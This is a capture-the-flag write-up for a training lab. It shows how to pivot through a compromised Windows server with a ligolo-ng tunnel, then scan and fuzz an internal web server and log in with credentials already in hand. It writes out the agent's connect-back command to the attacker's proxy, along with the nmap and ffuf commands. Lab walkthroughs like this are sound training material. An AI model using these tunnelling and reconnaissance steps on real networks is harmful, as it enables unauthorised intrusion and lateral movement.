---
title: "HackSmarter: PivotSmarter"
categories: ctf
tags: [pivoting, ligolo-ng, evil-winrm, windows, linux]
ctf:
  platform: HackSmarter
  machine: PivotSmarter
  os: Windows
  foothold: ligolo-ng pivot through a compromised Windows server
summary: >-
  We already hold credentials for an internal web server, but our attack machine cannot reach it directly. Using an already compromised Windows server as a jump host, we build a ligolo-ng tunnel into the internal network, reach the web server, log in with the provided credentials, and retrieve the final flag.
---


* TOC
{:toc}

## Scenario

We are on the Hack Smarter red team. During the engagement we have recovered credentials for an internal web server, but our attack machine has no direct route to it. We have, however, already compromised a Windows server that sits on the internal network. The goal is to connect to that Windows server with evil-winrm, use it as a proxy to reach the web server, log in with the provided credentials, and retrieve the final flag.

## Hosts and credentials

```
Windows server (jump host)   ws.lab   10.1.217.233
Web server (target)          web.lab  10.1.180.40
```

Windows server:

```
j.smith
REDACTED
```

Web server:

```
t.ramsbey
REDACTED
```

## Ligolo-ng setup

We use [ligolo-ng](https://github.com/nicocha30/ligolo-ng) to tunnel into the internal network through the Windows jump host.

First, create the ligolo TUN interface on Kali:

```
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

Start the proxy with a self-signed certificate:

```
./proxy -selfcert
```

![ligolo-ng proxy started](/assets/img/hacksmarter-pivotsmarter/01.png)

Upload the agent to the Windows server and connect back to the proxy on ligolo-ng's default port (11601):

```
./agent.exe -connect <VPN>:11601 --ignore-cert
```

![ligolo-ng agent connecting back to the proxy](/assets/img/hacksmarter-pivotsmarter/02.png)

When we first start the tunnel, the proxy cannot add routes yet:

![proxy unable to add routes before the route is created](/assets/img/hacksmarter-pivotsmarter/03.png)

Once the tunnel is up, we add a route for the internal subnet (10.1.180.0/24) through the ligolo interface:

```
sudo ip route add 10.1.180.0/24 dev ligolo
```

A quick note on the `240.0.0.1/32` address ligolo uses. The `/32` means a single host, not a range. Ligolo-ng uses `240.0.0.1` as a fake internal address for the attacking machine. An internal host sending traffic back to us cannot reach our real attack-machine IP, so ligolo pretends we are reachable at `240.0.0.1` and routes any traffic bound for that address back through the tunnel. In short:

```
10.1.180.0/24  = how we reach them (the internal network)
240.0.0.1/32   = how they reach us (our attack machine, via ligolo)
```

## Web server

With the tunnel established from the web server back to Kali, we can scan the host for open ports:

```
nmap 10.1.180.40 -Pn -vv
```

![nmap scan of the internal web server](/assets/img/hacksmarter-pivotsmarter/04.png)

Port 80 is open, so we browse to it and find the default Apache 2 page:

![default Apache 2 page on the web server](/assets/img/hacksmarter-pivotsmarter/05.png)

We expect a login page, so we enumerate `.html` files with ffuf:

```
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -u http://web.lab/FUZZ.html
```

![ffuf discovering login.html](/assets/img/hacksmarter-pivotsmarter/06.png)

ffuf finds a login page. We log in with the web server credentials provided at the start of the engagement:

![logging in with the provided web credentials](/assets/img/hacksmarter-pivotsmarter/07.png)

That gives us access and the final flag:

![final flag retrieved](/assets/img/hacksmarter-pivotsmarter/08.png)

```
HSM{...}
```

## References

- [ligolo-ng](https://github.com/nicocha30/ligolo-ng)
- [ligolo-ng v0.8.3 release](https://github.com/nicocha30/ligolo-ng/releases/tag/v0.8.3)
- [HackTricks: pivoting and tunneling](https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding)
